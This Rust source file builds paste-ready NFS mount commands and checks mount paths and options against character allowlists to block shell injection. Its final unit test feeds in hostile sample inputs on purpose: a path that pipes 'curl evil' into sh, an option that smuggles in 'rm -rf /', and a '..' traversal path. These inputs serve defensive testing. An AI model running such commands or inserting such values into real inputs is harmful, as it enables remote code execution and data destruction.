//! Mount command generation.

/// Characters permitted in values interpolated into a generated shell
/// `mount` command. Rejecting shell metacharacters (`;`, `&`, `|`, `$`,
/// backticks, quotes, spaces, ...) prevents command injection when the
/// user copies the generated line into a Linux client.
const SAFE_PATH_CHARS: &str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789/_-.";
const SAFE_OPTS_CHARS: &str =
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.:=-,";

/// Validate `mount_point` and raw `-o` `options` before they are embedded in
/// a paste-ready shell command. Shared by daemon config validation and GUI
/// inline validation so the rules cannot drift.
pub fn validate_mount_args(mount_point: &str, options: &str) -> Result<(), String> {
    let point = mount_point.trim();
    if point.is_empty() || !point.starts_with('/') || point.contains(char::is_whitespace) {
        return Err("挂载目录必须以 / 开头且不含空格".into());
    }
    if point.len() > 260
        || !point.chars().all(|c| SAFE_PATH_CHARS.contains(c))
        || point.contains("..")
    {
        return Err("挂载目录包含非法字符（仅允许字母、数字与 / _ . -）".into());
    }
    let opts = options.trim().trim_start_matches("-o").trim();
    if opts.len() > 512 || !opts.chars().all(|c| SAFE_OPTS_CHARS.contains(c)) {
        return Err("挂载参数包含非法字符（仅允许字母、数字与 _ . : = , -）".into());
    }
    Ok(())
}

/// Returns `(sudo_variant, plain_variant)`.
pub fn mount_commands(server_ip: &str, export_path: &str, mount_point: &str) -> (String, String) {
    let base = format!("mount -t nfs {}:{} {}", server_ip, export_path, mount_point);
    (format!("sudo {}", base), base)
}

/// One paste-ready line for the client: create the mount point, then mount.
///
/// ```text
/// sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o vers=3,nolock,proto=tcp 10.0.0.2:/share /mnt/nfs
/// ```
///
/// `options` is the raw `-o` payload (`vers=3,nolock`); passing `""` omits `-o`
/// entirely rather than emitting a dangling flag.
pub fn mount_command_line(
    server_ip: &str,
    export_path: &str,
    mount_point: &str,
    options: &str,
    use_sudo: bool,
) -> String {
    let prefix = if use_sudo { "sudo " } else { "" };
    let opts = options.trim().trim_start_matches("-o").trim();
    let opt_part = if opts.is_empty() {
        String::new()
    } else {
        format!("-o {} ", opts)
    };
    format!(
        "{prefix}mkdir -p {mount} && {prefix}mount -t nfs {opts}{ip}:{export} {mount}",
        prefix = prefix,
        mount = mount_point,
        opts = opt_part,
        ip = server_ip,
        export = export_path,
    )
}

/// Append explicit `port=` / `mountport=` options when the user has not
/// already overridden them. Linux clients then reach NFSv3 + MOUNTv3 on the
/// same TCP port without needing an rpcbind lookup on port 111.
pub fn with_port_options(options: &str, listen_port: u16) -> String {
    let opts = options.trim().trim_start_matches("-o").trim();
    let mut parts: Vec<String> = if opts.is_empty() {
        Vec::new()
    } else {
        opts.split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .collect()
    };
    let has_port = parts.iter().any(|p| p.starts_with("port="));
    let has_mountport = parts.iter().any(|p| p.starts_with("mountport="));
    if !has_port {
        parts.push(format!("port={}", listen_port));
    }
    if !has_mountport {
        parts.push(format!("mountport={}", listen_port));
    }
    parts.join(",")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn generates_sudo_and_plain() {
        let (s, p) = mount_commands("192.168.1.10", "/share", "/mnt/nfs");
        assert_eq!(s, "sudo mount -t nfs 192.168.1.10:/share /mnt/nfs");
        assert_eq!(p, "mount -t nfs 192.168.1.10:/share /mnt/nfs");
    }

    #[test]
    fn localhost_ip() {
        let (s, _) = mount_commands("127.0.0.1", "/data", "/mnt/d");
        assert!(s.contains("127.0.0.1:/data"));
    }

    #[test]
    fn full_line_chains_mkdir_and_mount() {
        let cmd = mount_command_line("10.0.0.2", "/share", "/mnt/nfs", "vers=3,nolock", true);
        assert_eq!(
            cmd,
            "sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o vers=3,nolock 10.0.0.2:/share /mnt/nfs"
        );
    }

    #[test]
    fn full_line_without_sudo_or_options() {
        let cmd = mount_command_line("10.0.0.2", "/share", "/mnt/nfs", "", false);
        assert_eq!(
            cmd,
            "mkdir -p /mnt/nfs && mount -t nfs 10.0.0.2:/share /mnt/nfs"
        );
    }

    #[test]
    fn options_already_prefixed_are_not_doubled() {
        let cmd = mount_command_line("a", "/b", "/c", "-o rw", true);
        assert!(cmd.contains("-o rw"));
        assert!(!cmd.contains("-o -o"));
    }

    #[test]
    fn port_options_are_appended_once() {
        assert_eq!(
            with_port_options("vers=3,nolock,proto=tcp", 2049),
            "vers=3,nolock,proto=tcp,port=2049,mountport=2049"
        );
        assert_eq!(
            with_port_options("vers=3,port=3049,mountport=3049", 2049),
            "vers=3,port=3049,mountport=3049"
        );
        assert_eq!(with_port_options("", 2049), "port=2049,mountport=2049");
    }

    #[test]
    fn validate_mount_args_accepts_defaults_and_rejects_injection() {
        assert!(validate_mount_args("/mnt/nfs", "vers=3,nolock,proto=tcp").is_ok());
        assert!(validate_mount_args("/mnt/nfs", "-o rw").is_ok());
        assert!(validate_mount_args("/mnt/nfs", "").is_ok());
        assert!(validate_mount_args("/mnt;curl evil|sh #", "").is_err());
        assert!(validate_mount_args("/mnt/nfs", "vers=3;rm -rf /").is_err());
        assert!(validate_mount_args("/mnt/../etc", "").is_err());
    }
}
